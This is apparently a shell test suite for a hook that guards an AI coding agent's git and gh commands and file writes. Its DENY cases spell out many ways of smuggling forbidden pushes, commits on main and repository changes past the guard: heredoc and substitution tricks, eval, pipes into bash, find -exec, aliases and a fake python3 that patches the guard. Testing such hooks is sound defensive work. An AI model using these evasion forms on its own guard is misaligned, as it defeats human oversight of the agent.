t ALLOW "cat <<EOF"$'\n'"it's \$(date)"$'\n'"EOF"
t DENY  "cat <<EOF"$'\n'"it's \$(git -C $WORK/on_main commit -m x)"$'\n'"EOF"
t DENY  "git commit -F - <<'A' -m \"\$(cat <<'EOF'"$'\n'"x"$'\n'"EOF"$'\n'")\""$'\n'"本文"$'\n'"A"
t DENY  "git -C \"\$(cat <<'EOF'"$'\n'"$WORK/on_main"$'\n'"EOF"$'\n'")\" commit -m x"
t DENY  "xargs -t \"\$(cat <<'EOF'"$'\n'"sh"$'\n'"EOF"$'\n'")\" -c 'git -C $WORK/on_main commit -m y'"
t ALLOW "git commit -m \"\$(cat <<'EOF'"$'\n'"直し"$'\n'" EOF"$'\n'")\""$'\n'"bash -x -c 'git -C $WORK/on_main commit -m y'"$'\n'"EOF"$'\n'")\""
t DENY  "git commit -q -F - <<'A' ; bash <<'B'"$'\n'"直し"$'\n'"A"$'\n'"bash -x -c 'git push origin main'"$'\n'"B"
t DENY  "git commit -F - <<EOF"$'\n'"\$(bash -x -c 'git -C $WORK/on_main commit -m y')"$'\n'"EOF"
t DENY  "git merge -q -F - feature/1-x <<'EOF'"$'\n'"取り込み"$'\n'"EOF"
t DENY  "git commit -q -m x <<'EOF' && git push -q origin feature/1-x"$'\n'"本文"$'\n'"EOF"
t ALLOW "gh pr comment 1 --body-file - <<'EOF' && git push -q origin feature/1-x"$'\n'"本文"$'\n'"EOF"
t DENY  "cat <<EOF"$'\n'"\`bash -x -c 'git -C $WORK/on_main commit -m y'\`"$'\n'"EOF"
t DENY  "cat <<EOF"$'\n'"it's \$(bash -x -c 'git -C $WORK/on_main commit -m y')"$'\n'"EOF"
t ALLOW "cat <<EOF"$'\n'"\\\$(bash -x -c 'git -C $WORK/on_main commit -m y')"$'\n'"EOF"
# 読めない文は、 書き込みがあると見る
t DENY  "bash <<'EOF'"$'\n'"bash -x -c 'g\"\"it push origin main'"
t DENY  "cat <<EOF"$'\n'"\$(bash -x -c 'g\"\"it push origin main'"$'\n'"EOF"
# 管から shell に渡す文・逆引用符の置換・中で流す gh の Repository の作成
t DENY  "echo 'git push origin main' | bash"
t DENY  "echo \`git -C $WORK/on_main commit -m x\`"
t DENY  "find . -maxdepth 0 -exec gh repo create x \\;"
t DENY  "find . -maxdepth 0 -exec gh repo fork MirumeAI/x \\;"
t DENY  "find . -maxdepth 0 -exec gh repo unarchive MirumeAI/x \\;"
t DENY  "find . -maxdepth 0 -exec gh repo deploy-key add k.pub \\;"
t DENY  "find . -maxdepth 0 -exec gh repo sync MirumeAI/x \\;"
t DENY  "find . -maxdepth 0 -exec gh secret set X \\;"
t DENY  "find . -maxdepth 0 -exec gh release create v9 \\;"
t DENY  "find . -maxdepth 0 -exec gh workflow run x.yml \\;"
t DENY  "find . -maxdepth 0 -exec gh api x --input f.json \\;"
t DENY  "find . -maxdepth 0 -exec git branch -D main \\;"
t DENY  "find . -maxdepth 0 -exec git tag v9 \\;"
t ALLOW "find . -maxdepth 0 -exec gh repo view MirumeAI/x \\;"
t ALLOW "find . -maxdepth 0 -exec git branch --list \\;"
# 同じ文の前の命令が今の Branch を切り替えうるときの、 今の Branch を動かす書き込み
t DENY  "git switch main && git commit -m x"
t DENY  "git checkout main && git merge feature/1-x && git push"
t DENY  "git checkout main; git cherry-pick abc"
t DENY  "git checkout -q main && git commit --amend --no-edit"
t DENY  "git checkout main && git push origin HEAD"
t DENY  "gh pr checkout 1 && git commit -m x"
t DENY  "gh co 1 && git commit -m x"
t DENY  "git zz main && git commit -m x"
t DENY  "git rebase main feature/1-x && git commit -m x"
t DENY  "git rebase --abort; git commit -m x"
t DENY  "git symbolic-ref HEAD refs/heads/main && git commit -m x"
t DENY  "git stash branch main && git commit -m x"
t DENY  "git bisect start && git commit -m x"
t DENY  "git submodule update && git commit -m x"
mkdir -p "$WORK/subgit"                       # submodule を組み込みの一覧に持つ git
printf '#!/bin/sh\n"%s" "$@" || exit $?\nfor a in "$@"; do [ "$a" = "--list-cmds=builtins" ] && echo submodule; done\nexit 0\n' "$(command -v git)" > "$WORK/subgit/git"
chmod +x "$WORK/subgit/git"
te DENY  "PATH=$WORK/subgit:$PATH" "git submodule update && git commit -m x"
te ALLOW "PATH=$WORK/subgit:$PATH" "git submodule update && git status"
t DENY  "cd $WORK/nope && git checkout main; git commit -m x"
t DENY  "git checkout main && git branch -m feature/9-z"
t DENY  "git switch main && git push"
t DENY  "git switch main && git push origin"
t ALLOW "git checkout main && git push origin feature/1-x"
t ALLOW "git checkout main && git status"
t ALLOW "git commit -m x && git switch main"
t ALLOW "git fetch -q origin && git rebase origin/main && git push"
t ALLOW "git stash && git commit -m x && git push"
t ALLOW "gh pr view 1 && git commit -m x"
t DENY  "git checkout main && git push origin @"
t DENY  "gh pr co 1 && git commit -m x"
t DENY  "gh -R o/r pr checkout 1 && git commit -m x"
t DENY  "gh --repo=o/r pr checkout 1 && git commit -m x"
t DENY  "gh --version && git commit -m x"
t DENY  "gh pr merge 1 --squash -d && git commit -m x"
t DENY  "gh pr merge 1 --squash --delete-branch && git commit -m x"
t DENY  "gh issue develop 1 -c && git commit -m x"
t ALLOW "gh issue view 1 && git commit -m x"
t ALLOW "gh -R o/r pr view 1 && git commit -m x"
te DENY  "PATH=$WORK/oldgit:$PATH" "git -c alias.co=checkout co main && git commit -m x"
# 2 つの名前の rebase は、 2 つめの名前の Branch を書き換える
t DENY  "git rebase feature/1-x main"
t DENY  "git rebase -i feature/1-x main"
t DENY  "git rebase -s ort feature/1-x main"
for _f in --onto -s --strategy -X --strategy-option -x --exec -C; do
  t DENY  "git rebase $_f feature/2-y feature/1-x main"
done
t DENY  "git rebase -x 'git status' feature/1-x main"
t DENY  "git rebase --onto feature/1-x HEAD~1 main"
t DENY  "git rebase --root main"
t ALLOW "git rebase main feature/1-x"
t ALLOW "git rebase main refs/heads/feature/1-x"
t ALLOW "git rebase --root feature/1-x"
t ALLOW "git rebase --onto origin/main HEAD~2"
# 文を heredoc で渡す形は、 許しの一覧の命令・旗・終わりの印・本文の形のときだけ data として読む
t DENY  "git commit -m \"\$(cat <<'EOF'"$'\n'"直し"$'\n'"EOF)\" ; bash -x -c 'git push origin main' ; echo \""$'\n'"EOF"$'\n'")\""
t DENY  "git commit -m \"\$(cat <<'EOF'"$'\n'"直し"$'\n'"EOF )\" ; bash -x -c 'git push origin main' ; echo \""$'\n'"EOF"$'\n'")\""
t DENY  "git commit -m \"\$(cat <<'EOF'"$'\n'"直し"$'\n'"EOFX)\" ; bash -x -c 'git push origin main' ; echo \""$'\n'"EOF"$'\n'")\""
t DENY  "git commit -m \"\$(cat <<-'EOF'"$'\n'"直し"$'\n\t'"EOF)\" ; bash -x -c 'git push origin main' ; echo \""$'\n\t'"EOF"$'\n'")\""
t DENY  "gh pr comment 1 --body \"\$(cat <<'EOF'"$'\n'"直し"$'\n'"EOF)\" ; bash -x -c 'git push origin main' ; echo \""$'\n'"EOF"$'\n'")\""
t DENY  "git commit -m \"\$(cat <<'EOF'"$'\n'"EOFX"$'\n'"EOF"$'\n'")\""
t DENY  "git commit -F - <<'EOF'"$'\n'"EOFX"$'\n'"EOF"
t DENY  "git commit -F - <<'E'OF"$'\n'"直し"$'\n'"EOF"$'\n'"bash -x -c 'git -C $WORK/on_main commit -m y'"$'\n'"E"
t DENY  "gh pr comment 1 --body-file - <<'E'OF"$'\n'"直し"$'\n'"EOF"$'\n'"bash -x -c 'git push origin main'"$'\n'"E"
t DENY  "cat <<E\"O\"F"$'\n'"x"$'\n'"EOF"$'\n'"bash -x -c 'git -C $WORK/on_main commit -m y'"$'\n'"E"
t DENY  "git commit -F - <<'EOF1'"$'\n'"直し"$'\n'"EOF1"
t DENY  "git commit -m \"\$(cat <<'EOF1'"$'\n'"直し"$'\n'"EOF1"$'\n'")\""
t ALLOW "git commit -F- <<'EOF'"$'\n'"直し"$'\n'"EOF"
t DENY  "git commit -F- <<'EOF'"$'\n'"直し"$'\n'"EOF"                    "$WORK/on_main"
t DENY  "gh pr merge 1 -m \"\$(cat <<'EOF'"$'\n'"--admin"$'\n'"EOF"$'\n'")\""
t DENY  "gh pr merge 1 -m \"\$(cat <<'EOF'"$'\n'"本文"$'\n'"EOF"$'\n'")\""
t DENY  "git branch -t \"\$(cat <<'EOF'"$'\n'"-f"$'\n'"EOF"$'\n'")\" main feature/1-x"
t DENY  "git commit -t \"\$(cat <<'EOF'"$'\n'"x.txt"$'\n'"EOF"$'\n'")\""
t DENY  "git commit -m \"\$(cat <<'EOF'"$'\n'"- 直し"$'\n'"EOF"$'\n'")\""
t DENY  "git commit -m \"\$X\$(cat <<'EOF'"$'\n'"直し"$'\n'"EOF"$'\n'")\""
t DENY  "env git commit -m \"\$(cat <<'EOF'"$'\n'"直し"$'\n'"EOF"$'\n'")\""
t ALLOW "git commit --message=\"\$(cat <<'EOF'"$'\n'"直し"$'\n'"EOF"$'\n'")\""
t ALLOW "gh pr create --title=\"\$(cat <<'EOF'"$'\n'"題"$'\n'"EOF"$'\n'")\" --body=\"\$(cat <<'EOF'"$'\n'"本文"$'\n'"EOF"$'\n'")\" && git push -q origin feature/1-x"
t ALLOW "gh pr edit 1 --body \"\$(cat <<'EOF'"$'\n'"本文 it's"$'\n'"EOF"$'\n'")\" && git push -q origin feature/1-x"
t ALLOW "gh issue comment 1 --body \"\$(cat <<'EOF'"$'\n'"本文"$'\n'"EOF"$'\n'")\" && git push -q origin feature/1-x"
# heredoc の終わりの印は、 確かめた形（引用で囲んだ英字と _・頭を逃がした英字と _・引用の無い英字と _）だけを読む
t DENY  "cat <<\$X"$'\n'"it's"$'\n'"\$X"
t DENY  "cat <<\$'EOF'"$'\n'"x"$'\n'"EOF"$'\n'"bash -x -c 'git -C $WORK/on_main commit -m y'"$'\n'"\$EOF"
t DENY  "cat <<\$\"EOF\""$'\n'"x"$'\n'"EOF"$'\n'"bash -x -c 'git -C $WORK/on_main commit -m y'"$'\n'"\$EOF"
t DENY  "cat <<\"a\\\"b\" # \""$'\n'"x"$'\n'"a\"b"$'\n'"bash -x -c 'git -C $WORK/on_main commit -m y'"$'\n'"a\\b # "
t DENY  "cat <<\$(x)"$'\n'"A"$'\n'"\$(x)"$'\n'"bash -x -c 'git -C $WORK/on_main commit -m y'"$'\n'"\$"
t DENY  "cat <<E\$'O'F"$'\n'"x"$'\n'"EOF"$'\n'"bash -x -c 'git -C $WORK/on_main commit -m y'"$'\n'"E\$OF"
t DENY  "cat <<'EOF1'"$'\n'"x"$'\n'"EOF1"
t DENY  "cat <<\"EOF1\""$'\n'"x"$'\n'"EOF1"
t DENY  "cat <<EOF1"$'\n'"x"$'\n'"EOF1"
t DENY  "git commit -F - <<\\EOF"$'\n'"直し"$'\n'"EOF"
t ALLOW "cat <<'EOF'"$'\n'"it's"$'\n'"EOF"
t ALLOW "cat <<\"EOF\""$'\n'"it's"$'\n'"EOF"
t ALLOW "cat <<EOF"$'\n'"it's"$'\n'"EOF"
t ALLOW "cat <<\\EOF"$'\n'"it's"$'\n'"EOF"
t ALLOW "cat <<-'EOF'"$'\n\t'"it's"$'\n\t'"EOF"
# 許しの一覧は、 命令の文の頂の段だけで効く（置換・包み・eval の中の文では data にしない）
t DENY  "x=\`gh pr create --title t --body \"\$(cat <<'EOF'"$'\n'"直し"$'\n'"EO\\"$'\n'"F)\" ; bash -x -c 'git -C $WORK/on_main commit -m y'"$'\n'"EOF"$'\n'")\"\`"
t DENY  "bash -c \"gh pr create --title t --body \\\"\\\$(cat <<'EOF'"$'\n'"直し"$'\n'"EO\\"$'\n'"F)\\\" ; bash -x -c 'git -C $WORK/on_main commit -m y'"$'\n'"EOF"$'\n'")\\\"\""
t DENY  "eval \"gh pr create --title t --body \\\"\\\$(cat <<'EOF'"$'\n'"直し"$'\n'"EO\\"$'\n'"F)\\\" ; bash -x -c 'git -C $WORK/on_main commit -m y'"$'\n'"EOF"$'\n'")\\\"\""
t DENY  "bash -c \"git commit -m \\\"\\\$(cat <<'EOF'"$'\n'"直し"$'\n'"EOF"$'\n'")\\\"\""
t DENY  "x=\$(git commit -F - <<'EOF'"$'\n'"直し"$'\n'"EOF"$'\n'")"
# 読み方の中の失敗と、 答えの印の誤り（主の script の一部を置き換えて流す偽の python3。 #597 から、 主の script は
# 標準入力でなく道で渡すので、 道の script を置き換えた写しを流す）
mkdir -p "$WORK/py_exc" "$WORK/py_jsw"
cat > "$WORK/py_mod.py" <<'PYMOD'
import subprocess, sys
rule, args = sys.argv[1], sys.argv[2:]
old, new = open(rule, 'rb').read().split(b'\0')
k = next((i for i, a in enumerate(args) if a.endswith('guard_main.py')), None)
if k is None:
    sys.exit(1)
src = open(args[k], 'rb').read()
if old not in src:
    sys.exit(1)
open(rule + '.hit', 'w').close()
open(rule + '.py', 'wb').write(src.replace(old, new, 1))
args[k] = rule + '.py'
sys.exit(subprocess.run([sys.executable] + args).returncode)
PYMOD
for _d in py_exc py_jsw; do
  printf '#!/bin/sh\nfor a in "$@"; do [ "$a" = "-" ] && exec "%s" "%s" "%s" "$@"; done\nexec "%s" "$@"\n' \
    "$REAL_PY" "$WORK/py_mod.py" "$WORK/$_d/rule" "$REAL_PY" > "$WORK/$_d/python3"
  chmod +x "$WORK/$_d/python3"
done
printf 'def check_bash(cmd):\n\0def check_bash(cmd):\n    raise ValueError(1)\n' > "$WORK/py_exc/rule"
printf "OUT_ALLOW = '@@GUARD@@ALLOW'\0OUT_ALLOW = '@@GUARD@@ALLOW2'" > "$WORK/py_jsw/rule"
grp_begin                                     # 下の照らしは、 この 2 件が残した印を見る（同じ組で流す）
te DENY  "PATH=$WORK/py_exc:$PATH" "ls"
te DENY  "PATH=$WORK/py_jsw:$PATH" "git status"
for _d in py_exc py_jsw; do                   # 置き換えが当たった（試験が空振りしていない）
  tcheck "偽の python3 の置き換えが当たらない（$_d）" test -f "$WORK/$_d/rule.hit"
done
grp_end

# GitHub の上の設定の変更（その 2）
t DENY  "gh repo create MirumeAI/x --private"
t DENY  "gh repo new x"
t DENY  "gh repo fork MirumeAI/x"
t DENY  "gh repo sync MirumeAI/x"
t DENY  "gh repo sync --branch main MirumeAI/x"
t ALLOW "gh repo sync"
t ALLOW "gh repo sync --branch main"
t ALLOW "gh repo view MirumeAI/x"

echo "== Core の置き場（development-docs#1064）=="
# 家の下の MirumeAI/（共通ルールの clone の隣）と、 その外の案件のフォルダに見立てた所。 URL は形だけで、 網には出ない
H="$WORK/home"; mkdir -p "$H/MirumeAI" "$H/case"
setup_with_origin() { setup_repo "$1" "$2"; git -C "$1" remote add origin "$3"; }
setup_with_origin "$H/MirumeAI/GDM-inspection" feature/1-x https://github.com/MirumeAI/GDM-inspection.git
git -C "$H/MirumeAI/GDM-inspection" worktree add -q -b feature/9-x "$H/MirumeAI/GDM-inspection-9"
setup_with_origin "$H/case/GDM-inspection" feature/1-x https://github.com/MirumeAI/GDM-inspection.git
setup_with_origin "$H/case/GDM-inspection-engine" feature/1-x git@github.com:MirumeAI/GDM-inspection-engine.git
setup_with_origin "$H/case/GDM-machine-vision" feature/1-x https://github.com/MirumeAI/GDM-machine-vision.git
setup_with_origin "$H/case/customer-x" feature/1-x https://github.com/MirumeAI/customer-x.git
# 外の clone の作業ツリーを MirumeAI/ の下に置いた物と、 外の clone を指すリンク（どちらも外の扱い）
git -C "$H/case/GDM-inspection" worktree add -q -b feature/10-y "$H/MirumeAI/GDM-inspection-10"
ln -s "$H/case/GDM-inspection" "$H/MirumeAI/link-core"
# pushurl だけが Core を指す Repository
setup_with_origin "$H/case/push-only" feature/1-x https://github.com/MirumeAI/customer-y.git
git -C "$H/case/push-only" config remote.origin.pushurl https://github.com/MirumeAI/GDM-inspection.git
tc() { GUARD_HOME="$H" t "$@"; }

# 外の Core の Repository の commit を作る・送る・取る
for c in "git commit -m x" "git commit --allow-empty -m x" "git fetch" "git fetch origin" "git pull" \
         "git push origin feature/1-x" "git merge x" "git rebase main" "git cherry-pick x" "git revert x" \
         "git am x" "git remote update"; do
  tc DENY "$c" "$H/case/GDM-inspection"
done
tc DENY  "git fetch origin"                              "$H/case/GDM-inspection-engine"
tc DENY  "git -C $H/case/GDM-inspection fetch"          "$H"
tc DENY  "cd $H/case/GDM-inspection && git fetch"       "$H"
tc DENY  "git fetch"                                     "$H/MirumeAI/GDM-inspection-10"
tc DENY  "git fetch"                                     "$H/MirumeAI/link-core"
tc DENY  "git commit -m x"                               "$H/case/push-only"
tc DENY  "git push https://github.com/MirumeAI/GDM-inspection feature/1-x" "$H/case/customer-x"
# Core の作業ツリーを作る・動かす
tc DENY  "git worktree add ../GDM-inspection-11 -b feature/11-z"              "$H/case/GDM-inspection"
tc DENY  "git worktree add $H/MirumeAI/GDM-inspection-12 -b feature/12-w"     "$H/case/GDM-inspection"
tc DENY  "git worktree add $H/case/GDM-inspection-13 -b feature/13-v"         "$H/MirumeAI/GDM-inspection"
tc DENY  "git worktree move $H/MirumeAI/GDM-inspection-9 $H/case/moved"       "$H/MirumeAI/GDM-inspection"
tc DENY  "git worktree add --weird ../GDM-inspection-14"                      "$H/MirumeAI/GDM-inspection"
tc DENY  "git worktree add \$D -b feature/15-u"                               "$H/MirumeAI/GDM-inspection"
# Core の clone を作る
tc DENY  "git clone https://github.com/MirumeAI/GDM-inspection"                "$H/case"
tc DENY  "git clone https://GitHub.com/MirumeAI/GDM-Inspection.git/ x"         "$H/case"
tc DENY  "git clone git@github.com:MirumeAI/GDM-inspection-engine.git"         "$H/case"
tc DENY  "git clone -b main --depth 1 https://github.com/MirumeAI/GDM-inspection $H/case/y" "$H/MirumeAI"
tc DENY  "git clone https://github.com/MirumeAI/GDM-inspection ~/case/q"       "$H/MirumeAI"
tc DENY  "git clone --separate-git-dir $H/case/g https://github.com/MirumeAI/GDM-inspection" "$H/MirumeAI"
tc DENY  "git clone $H/case/GDM-inspection z"                                  "$H/case"
tc DENY  "git clone --weird https://github.com/MirumeAI/GDM-inspection"        "$H/MirumeAI"
tc DENY  "git clone https://github.com/MirumeAI/GDM-inspection \$D"            "$H/MirumeAI"
tc DENY  "gh repo clone MirumeAI/GDM-inspection"                               "$H/case"
tc DENY  "gh repo clone MirumeAI/GDM-inspection-engine x -- -q"                "$H/case"
tc DENY  "cd $H/case && gh repo clone MirumeAI/GDM-inspection"                 "$H/MirumeAI"

# 共通ルールの clone の隣の中の Core の作業は通す
for c in "git commit -m x" "git fetch" "git pull" "git push origin feature/1-x" "git status"; do
  tc ALLOW "$c" "$H/MirumeAI/GDM-inspection"
done
tc ALLOW "git fetch"                                                 "$H/MirumeAI/GDM-inspection-9"
tc ALLOW "git worktree add ../GDM-inspection-16 -b feature/16-t"    "$H/MirumeAI/GDM-inspection"
tc ALLOW "git clone https://github.com/MirumeAI/GDM-inspection"      "$H/MirumeAI"
tc ALLOW "git clone -q https://github.com/MirumeAI/GDM-inspection-engine ~/MirumeAI/GDM-inspection-engine" "$H/case"
tc ALLOW "gh repo clone MirumeAI/GDM-inspection-engine"              "$H/MirumeAI"
# 外の Core でも、 読むだけ・片付け・Issue と Pull Request の操作は通す
for c in "git status" "git log --oneline -1" "git diff" "git show HEAD" "git worktree list" "git worktree prune"; do
  tc ALLOW "$c" "$H/case/GDM-inspection"
done
tc ALLOW "gh issue create --repo MirumeAI/GDM-inspection --title x --body y"     "$H/case/customer-x"
tc ALLOW "gh issue comment 5 --repo MirumeAI/GDM-inspection-engine --body y"     "$H/case/customer-x"
tc ALLOW "gh pr view 5 --repo MirumeAI/GDM-inspection"                           "$H/case/customer-x"
# マシンビジョンの Core（#1064 の決定の外）と、 案件の顧客 Repository は止めない
for c in "git commit -m x" "git fetch" "git push origin feature/1-x"; do
  tc ALLOW "$c" "$H/case/GDM-machine-vision"
  tc ALLOW "$c" "$H/case/customer-x"
done
tc ALLOW "git clone https://github.com/MirumeAI/GDM-machine-vision"   "$H/case"
tc ALLOW "git clone https://github.com/MirumeAI/customer-x"           "$H/case"
# -C・cd の先と作る先の `~` は家の道として読む
setup_with_origin "$H/case/PDM" feature/1-x https://github.com/MirumeAI/PDM.git
tc DENY  "git -C ~/case/GDM-inspection fetch"                                     "$H"
tc DENY  "cd ~/case/GDM-inspection && git commit -m x"                            "$H"
tc DENY  "cd ~ && cd case/GDM-inspection-engine && git fetch"                     "$H"
tc DENY  "git -C ~/MirumeAI/GDM-inspection worktree add ~/case/wt -b feature/17-s" "$H"
tc DENY  "cd ~/case && git clone https://github.com/MirumeAI/GDM-inspection"      "$H/MirumeAI"
tc DENY  "cd ~/case && gh repo clone MirumeAI/GDM-inspection-engine"              "$H/MirumeAI"
tc ALLOW "git -C ~/MirumeAI/GDM-inspection fetch"                                 "$H/case"
tc ALLOW "cd ~/MirumeAI && git clone https://github.com/MirumeAI/GDM-inspection"  "$H/case"
# 頭の `$HOME`・`${HOME}`（とその下）も家の道として読む（#471 の Reviewer B の 2 回目の MINOR-1）
tc DENY  "git -C \$HOME/case/GDM-inspection fetch"                                 "$H"
tc DENY  "git -C \"\$HOME/case/GDM-inspection\" pull 2>&1 | tail -3"                "$H"
tc DENY  "git -C \$HOME/case/GDM-inspection pull | cat"                             "$H"
tc DENY  "cd \"\${HOME}/case/GDM-inspection\" && git fetch 2>&1 | tail -3"          "$H"
tc DENY  "git -C \${HOME}/case/GDM-inspection fetch | cat"                          "$H"
tc DENY  "{ git -C \${HOME}/case/GDM-inspection-engine fetch; } | cat"              "$H"
tc DENY  "git -C \"\$HOME/MirumeAI/GDM-inspection\" worktree add ../../case/wt3 2>&1 | tail -1" "$H"
tc DENY  "cd \$HOME/case && gh repo clone MirumeAI/GDM-inspection 2>&1 | tail -1"  "$H/MirumeAI"
tc ALLOW "git -C \"\$HOME/MirumeAI/GDM-inspection\" fetch 2>&1 | tail -1"           "$H/case"
tc ALLOW "cd \${HOME}/MirumeAI && git clone https://github.com/MirumeAI/GDM-inspection 2>&1 | tail -1" "$H/case"
tc ALLOW "cd \${HOME}/MirumeAI && git clone https://github.com/MirumeAI/GDM-inspection" "$H/case"
# 作る先の頭の `$HOME`・`${HOME}` も家の道として読む（place_of。 読まないと、 作る先が読めずに隣の中でも止める）
tc ALLOW "git worktree add \$HOME/MirumeAI/GDM-inspection-18 -b feature/18-r"     "$H/MirumeAI/GDM-inspection"
tc ALLOW "git worktree add \"\${HOME}/MirumeAI/GDM-inspection-19\" -b feature/19-q" "$H/MirumeAI/GDM-inspection"
tc ALLOW "git clone https://github.com/MirumeAI/GDM-inspection \$HOME/MirumeAI/GDM-inspection-x" "$H/case"
tc ALLOW "gh repo clone MirumeAI/GDM-inspection \${HOME}/MirumeAI/GDM-inspection-y" "$H/case"
tc DENY  "git worktree add \$HOME/case/wt4 -b feature/20-p"                       "$H/MirumeAI/GDM-inspection"
tc DENY  "git clone https://github.com/MirumeAI/GDM-inspection \${HOME}/case/z"    "$H/MirumeAI"
# Core の照らしは、 前の読み方（raw）と #472 の後の合わさった読み方（joined）の両方で流れる。 片方の読み方だけが
# 止める形も置き、 どちらかが抜けたら気づけるようにする（#471 の Reviewer A の 2 回目の MINOR-1・B の 2 回目の MINOR-2）
# 管のある形（読めない形。 fetch・pull・clone は #472 の書き込みに数えないので、 raw の読み方が止める）
tc DENY  "cd ~/case/GDM-inspection && git fetch 2>&1 | tail -1"                   "$H"
tc DENY  "git -C ~/case/GDM-inspection pull 2>&1 | tail -1"                       "$H"
tc DENY  "git -C $H/case/GDM-inspection-engine fetch | cat"                       "$H"
tc DENY  "cd ~/case && gh repo clone MirumeAI/GDM-inspection 2>&1 | tail -1"      "$H/MirumeAI"
tc ALLOW "git -C ~/MirumeAI/GDM-inspection fetch 2>&1 | tail -1"                  "$H/case"
# 続けた cd・pushd・`;`・別名（joined の読み方が止める）
tc DENY  "cd $H/case && cd GDM-inspection && git fetch"                           "$H"
tc DENY  "cd $H/case/GDM-inspection; git fetch"                                   "$H"
tc DENY  "pushd $H/case/GDM-inspection && git fetch"                              "$H"
tc DENY  "git -c alias.zz=fetch zz"                                               "$H/case/GDM-inspection"
# Core の前の名前（GitHub が今の Core へ転送する）も Core と読む
tc DENY  "git clone https://github.com/MirumeAI/PDM"                              "$H/case"
tc DENY  "git clone git@github.com:MirumeAI/Image-Acquisition-PDM.git"            "$H/case"
tc DENY  "gh repo clone MirumeAI/Image-Acquisition-PDM"                           "$H/case"
tc DENY  "git fetch"                                                              "$H/case/PDM"
# remote の旗を飛ばして子命令を読む・--git-dir で別の Repository を指す remote と worktree は止める
tc DENY  "git remote -v update"                                                   "$H/case/GDM-inspection"
tc DENY  "git --git-dir=$H/case/GDM-inspection/.git remote update"                "$H"
tc DENY  "git --git-dir=$H/case/GDM-inspection/.git worktree add $H/case/wt2"     "$H"
tc ALLOW "git remote -v"                                                          "$H/case/GDM-inspection"
# -C の先が読めない（ほかの $ のある道）ときは、 Core かを決められないので、 Core の照らしは通して決まりの文に
# 任せる（そのような場所の commit は、 Branch の照らしが Branch を読めずに止める）
tc ALLOW "git -C \$X fetch"                                           "$H/case"
tc ALLOW "git -C \$HOMEX/case/GDM-inspection fetch"                   "$H"
tc DENY  "git -C \$X commit -m x"                                     "$H/case"

echo "== 案件のフォルダの versions.dev.yaml（development-docs#1209 の決定 4-a と 1-a。 #574）=="
# 家の下の MirumeAI/ と試しの置き場は通し、 その外（案件のフォルダ）は止める。 マシンビジョンの組は通す
mkdir -p "$H/case/repo" "$H/case/mv" "$H/.cache/mirumeai/try/w/repo" "$H/MirumeAI/x"
printf 'schema_version: 4\ncore_set: machine_vision\n' > "$H/case/mv/versions.yaml"
printf 'schema_version: 3\n# core_set: machine_vision\n' > "$H/case/repo/versions.yaml"
for tool in Write Edit MultiEdit; do
  tc DENY  "$H/case/repo/versions.dev.yaml"                 "$H/case" "$tool"
  tc ALLOW "$H/MirumeAI/x/versions.dev.yaml"                "$H/case" "$tool"
  tc ALLOW "$H/.cache/mirumeai/try/w/repo/versions.dev.yaml" "$H/case" "$tool"
  tc ALLOW "$H/case/mv/versions.dev.yaml"                   "$H/case" "$tool"
done
tc DENY  "versions.dev.yaml"                    "$H/case/repo" Write     # 相対の道（流す所から読む）
tc DENY  "$H/case/repo/Versions.Dev.YAML"       "$H/case" Write          # 大文字と小文字
tc DENY  "$H/case/repo/versions.dev.yaml. "     "$H/case" Write          # 末尾の点と空白
tc DENY  '~/case/repo/versions.dev.yaml'        "$H/case" Write          # 家の道の略
tc DENY  "$H/case/new/versions.dev.yaml"        "$H/case" Write          # versions.yaml が無い所
tc DENY  "$H/MirumeAI/../case/repo/versions.dev.yaml" "$H/case" Write    # 道の中の「..」
tc DENY  "$H/MirumeAI/link-core/versions.dev.yaml" "$H/case" Write       # MirumeAI/ の下のリンクが外を指す
tc ALLOW "$H/case/repo/versions.yaml"           "$H/case" Write          # ほかの名前は今までどおり
tc ALLOW "$H/case/repo/versions.dev.yaml.bak"   "$H/case" Write

echo "== 守りの穴を塞ぐ（#594。 development-docs#1253 の段 1）=="
# 試しの家: 読み込み元の clone（MirumeAI/development-docs・MirumeAI/.github。 main）と、 その作業ツリー（作業 Branch）、
# ほかの main の clone、 作業 Branch の clone、 個人の設定のフックが指す別の場所のガードの clone。 どれも .claude/hooks/
# と .claude/settings.json を持つ
R="$WORK/rshome"
setup_guarded() {
  setup_repo "$1" "$2"
  mkdir -p "$1/.claude/hooks"; printf 'x\n' > "$1/.claude/hooks/guard-main.sh"; printf '{}\n' > "$1/.claude/settings.json"
}
setup_guarded "$R/MirumeAI/development-docs" main
setup_guarded "$R/MirumeAI/.github" main
git -C "$R/MirumeAI/development-docs" worktree add -q -b feature/9-x "$R/MirumeAI/development-docs-9"
mkdir -p "$R/MirumeAI/development-docs-9/.claude/hooks"
setup_guarded "$R/MirumeAI/dev-portal" main
setup_guarded "$R/work_feat" feature/1-x
setup_guarded "$R/alt/dd" main
mkdir -p "$R/.claude/hooks" "$R/scratch"
printf '{"hooks":{"PreToolUse":[{"matcher":"Bash","hooks":[{"type":"command","command":"g=%s/alt/dd/.claude/hooks/guard-main.sh; bash \\"$g\\""}]}]}}\n' "$R" > "$R/.claude/settings.json"
printf 'x\n' > "$R/scratch/g.sh"
printf '本文\nHuman Verification: PASS\n' > "$R/scratch/hv.md"
printf '本文\n' > "$R/scratch/ok.md"
ln -s "$R/.claude/settings.json" "$R/scratch/lnk"
RSD="$R/MirumeAI/development-docs"
ln -s "$RSD" "$R/scratch/rslink"
tg() { GUARD_HOME="$R" t "$1" "$2" "${3:-$R/work_feat}" "${4:-Bash}"; }

# G-1: gh の旗（-R・--repo とその値）を子命令の前と間に置く形・--admin の = の形
t DENY  "gh -R o/r release create v9.9.9"
t DENY  "gh --repo o/r release delete v1"
t DENY  "gh --repo=o/r release upload v1 x.zip"
t DENY  "gh -Ro/r release edit v1"
t DENY  "gh --repo=o/r secret set X"
t DENY  "gh -R o/r variable set X"
t DENY  "gh -R o/r ruleset list"
t DENY  "gh -R o/r workflow run x.yml"
t DENY  "gh workflow -R o/r run x.yml"
t DENY  "gh --repo o/r workflow disable x.yml"
t DENY  "gh -R o/r repo edit --visibility public"
t DENY  "gh -R o/r pr merge 5 --admin --match-head-commit abc"
t DENY  "gh pr merge 5 --admin=true --match-head-commit abc"
t DENY  "gh pr merge 5 --admin=false --match-head-commit abc"
t DENY  "gh -R o/r release create v1 | cat"
t DENY  "gh -R o/r workflow run x.yml 2>&1 | tail -1"
t ALLOW "gh -R o/r release list"
t ALLOW "gh -R o/r release view v1"
t ALLOW "gh -R o/r release view v1 | head -3"
t ALLOW "gh -R o/r pr view 5"
t ALLOW "gh -R o/r workflow list"
t ALLOW "gh --repo o/r issue list --label bug"
t ALLOW "gh --help"

